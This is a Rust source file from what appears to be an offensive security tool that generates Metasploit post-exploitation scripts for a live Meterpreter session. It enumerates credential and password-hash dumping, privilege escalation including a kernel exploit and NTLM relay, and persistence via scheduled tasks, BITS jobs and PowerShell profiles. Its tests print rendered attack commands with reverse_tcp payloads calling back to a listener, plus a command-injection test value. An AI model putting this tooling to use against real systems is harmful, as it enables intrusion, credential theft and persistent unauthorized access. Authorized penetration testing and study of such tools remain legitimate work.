//! Post-exploitation resource scripts for an existing Meterpreter session.
//!
//! Every line is a fixed Metasploit command; the only parameters are a numeric session id,
//! a validated listener address and a DC IP, so nothing free-form ever reaches msfconsole
//! console input (where `!cmd` and `irb` are shell/Ruby escapes).

mod scripts;

use std::net::IpAddr;
use std::path::{Path, PathBuf};

use clap::ValueEnum;
use serde::{Deserialize, Serialize};

use crate::config::RunContext;
use crate::error::FatratError;
use crate::listener::check_name;
use crate::msfvenom::Artifact;
use crate::spec::Lhost;
use crate::verify::{self, ArtifactKind};

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize, ValueEnum)]
#[serde(rename_all = "kebab-case")]
#[value(rename_all = "kebab-case")]
pub enum Platform {
    Windows,
    Linux,
    Multi,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize, ValueEnum)]
#[serde(rename_all = "kebab-case")]
#[value(rename_all = "kebab-case")]
pub enum PostScript {
    /// Identity and environment of the session (any platform)
    Sysinfo,
    /// Host reconnaissance: VM check, users, shares, domains, devices, USB, LNK and browser history (Windows)
    Recon,
    /// Network posture: sockets, routes, ARP sweep and ping sweep (Windows)
    Network,
    /// Privilege escalation suggestions for the session (any platform)
    Privesc,
    /// Linux privilege escalation: suggestions plus the CVE-2026-46300 kernel LPE (needs --lhost/--lport)
    PrivescLinux,
    /// Domain privilege escalation: suggestions plus NTLM relay to self for SYSTEM (needs --lhost/--lport/--rhosts DC IP)
    PrivescWindows,
    /// Move the session into a stable process without losing it (Windows)
    Migrate,
    /// Application credentials: browsers, FTP, SSH, keyrings, Windows credential collector (any platform)
    Credentials,
    /// Password hashes from SAM or /etc/shadow (Windows or Linux)
    Hashdump,
    /// Host reconnaissance for Linux: VM check, services, network, configs
    LinuxRecon,
    /// SYSTEM persistence through the Windows Telemetry scheduled task (needs --lhost/--lport)
    PersistTelemetry,
    /// SYSTEM persistence through a Microsoft BITS job (needs --lhost/--lport)
    PersistBits,
    /// Persistence through a PowerShell profile (needs --lhost/--lport)
    PersistPowershell,
}

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct PostOptions {
    /// `None` targets the current session (`SESSION=-1`)
    pub session: Option<u32>,
    pub lhost: Option<Lhost>,
    pub lport: Option<u16>,
    /// Domain controller IP (only `privesc-windows` uses it)
    pub rhosts: Option<IpAddr>,
}

impl PostOptions {
    fn listener(&self, script: PostScript) -> Result<(String, String), FatratError> {
        let missing = |field: &str| FatratError::Spec {
            field: field.into(),
            value: script.name().into(),
            reason: format!("`{}` needs --lhost and --lport", script.name()),
        };
        let lhost = self
            .lhost
            .as_ref()
            .ok_or_else(|| missing("/lhost"))?
            .to_string();
        let lport = self.lport.ok_or_else(|| missing("/lport"))?;
        if lport == 0 {
            return Err(FatratError::Spec {
                field: "/lport".into(),
                value: "0".into(),
                reason: "port must be in 1..=65535".into(),
            });
        }
        Ok((lhost, lport.to_string()))
    }
}

pub fn render(script: PostScript, opts: &PostOptions) -> Result<String, FatratError> {
    let lines = script.lines(opts)?;
    if lines.is_empty() {
        return Err(FatratError::Spec {
            field: "/script".into(),
            value: script.name().into(),
            reason: "script has no lines".into(),
        });
    }
    let mut out = lines.join("\n");
    out.push('\n');
    Ok(out)
}

#[derive(Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct ScriptInfo {
    pub name: &'static str,
    pub platform: Platform,
    pub intrusive: bool,
    pub needs_listener: bool,
    pub needs_rhosts: bool,
}

pub fn list() -> Vec<ScriptInfo> {
    PostScript::ALL
        .iter()
        .map(|script| {
            let needs = |opts: &PostOptions| script.lines(opts).is_err();
            let base = PostOptions {
                session: None,
                lhost: None,
                lport: None,
                rhosts: None,
            };
            let with_listener = PostOptions {
                lhost: Some("127.0.0.1".parse().unwrap()),
                lport: Some(4444),
                ..PostOptions {
                    session: None,
                    lhost: None,
                    lport: None,
                    rhosts: None,
                }
            };
            ScriptInfo {
                name: script.name(),
                platform: script.platform(),
                intrusive: script.intrusive(),
                needs_listener: needs(&base) && !needs(&with_listener),
                needs_rhosts: needs(&with_listener),
            }
        })
        .collect()
}

pub fn rc_path(ctx: &RunContext, script: PostScript, name: Option<&str>) -> PathBuf {
    let name = name.unwrap_or_else(|| script.name());
    ctx.out_dir.join("post").join(format!("{name}.rc"))
}

pub fn write_rc(
    ctx: &RunContext,
    script: PostScript,
    opts: &PostOptions,
    name: Option<&str>,
) -> Result<Artifact, FatratError> {
    let path = rc_path(ctx, script, name);
    let stem = path
        .file_stem()
        .map_or_else(String::new, |s| s.to_string_lossy().into_owned());
    check_name(&stem)?;
    let dir = path.parent().expect("rc path has a parent");
    std::fs::create_dir_all(dir)?;
    let staged = dir.join(format!(
        ".{}.rc.partial",
        path.file_stem().unwrap_or_default().to_string_lossy()
    ));
    std::fs::write(&staged, render(script, opts)?)?;
    std::fs::rename(&staged, &path)?;
    let verified = verify::verify_artifact(&path, ArtifactKind::Text)?;
    Ok(Artifact {
        path,
        kind: ArtifactKind::Text,
        argv: Vec::new(),
        bytes: Some(verified.bytes),
        sha256: Some(verified.sha256),
    })
}

pub fn exists(path: &Path) -> bool {
    path.is_file()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn opts() -> PostOptions {
        PostOptions {
            session: None,
            lhost: None,
            lport: None,
            rhosts: None,
        }
    }

    #[test]
    fn an_injected_lhost_never_becomes_a_value() {
        assert!("10.0.0.5\n!id".parse::<Lhost>().is_err());
        assert!(serde_json::from_value::<PostOptions>(
            serde_json::json!({ "lhost": "10.0.0.5\n!id" })
        )
        .is_err());
    }

    #[test]
    fn default_session_targets_the_current_one() {
        let rc = render(PostScript::Privesc, &opts()).unwrap();
        assert_eq!(rc, "getsystem\ngetuid\nrun post/multi/recon/local_exploit_suggester SESSION=-1 Verbose=true\n");
    }

    #[test]
    fn explicit_session_is_applied_to_every_module_line() {
        let rc = render(
            PostScript::Migrate,
            &PostOptions {
                session: Some(7),
                ..opts()
            },
        )
        .unwrap();
        assert!(rc.starts_with("run post/windows/manage/priv_migrate SESSION=7\n"));
        assert!(!rc.contains("SESSION=-1"));
    }

    #[test]
    fn session_reference_is_only_ever_a_number() {
        let all = PostOptions {
            session: Some(u32::MAX),
            lhost: Some("10.0.0.5".parse().unwrap()),
            lport: Some(4444),
            rhosts: Some("10.0.0.10".parse().unwrap()),
        };
        for script in PostScript::ALL {
            for line in render(*script, &all).unwrap().lines() {
                for token in line.split(' ') {
                    if let Some(value) = token.strip_prefix("SESSION=") {
                        assert!(value.chars().all(|c| c.is_ascii_digit()), "{line}");
                    }
                }
                assert!(!line.contains(['\r', '\0', '!']));
            }
        }
    }

    #[test]
    fn intrusive_scripts_refuse_to_render_without_their_parameters() {
        for script in [
            PostScript::PrivescLinux,
            PostScript::PersistTelemetry,
            PostScript::PersistBits,
            PostScript::PersistPowershell,
        ] {
            assert!(render(script, &opts()).is_err(), "{}", script.name());
        }
        let with_listener = PostOptions {
            lhost: Some("10.0.0.5".parse().unwrap()),
            lport: Some(4444),
            ..opts()
        };
        assert!(render(PostScript::PrivescWindows, &with_listener).is_err());
        let rc = render(PostScript::PersistTelemetry, &with_listener).unwrap();
        assert_eq!(rc, "use exploit/windows/persistence/telemetry\nset SESSION -1\nset PAYLOAD windows/meterpreter/reverse_tcp\nset LHOST 10.0.0.5\nset LPORT 4444\nrun -j\n");
    }

    #[test]
    fn domain_privesc_passes_the_dc_as_rhosts() {
        let rc = render(
            PostScript::PrivescWindows,
            &PostOptions {
                lhost: Some("10.0.0.5".parse().unwrap()),
                lport: Some(4444),
                rhosts: Some("10.0.0.10".parse().unwrap()),
                ..opts()
            },
        )
        .unwrap();
        assert!(rc.contains("set RHOSTS 10.0.0.10\n"));
        assert!(rc.contains("use exploit/windows/local/ntlm_relay_2_self\n"));
    }

    #[test]
    fn catalog_exposes_requirements() {
        let listed = list();
        assert_eq!(listed.len(), PostScript::ALL.len());
        let find = |name: &str| listed.iter().find(|s| s.name == name).unwrap();
        assert!(!find("privesc").needs_listener && !find("privesc").intrusive);
        assert!(find("persist-bits").needs_listener && find("persist-bits").intrusive);
        assert!(find("privesc-windows").needs_rhosts);
        assert_eq!(find("linux-recon").platform, Platform::Linux);
    }
}
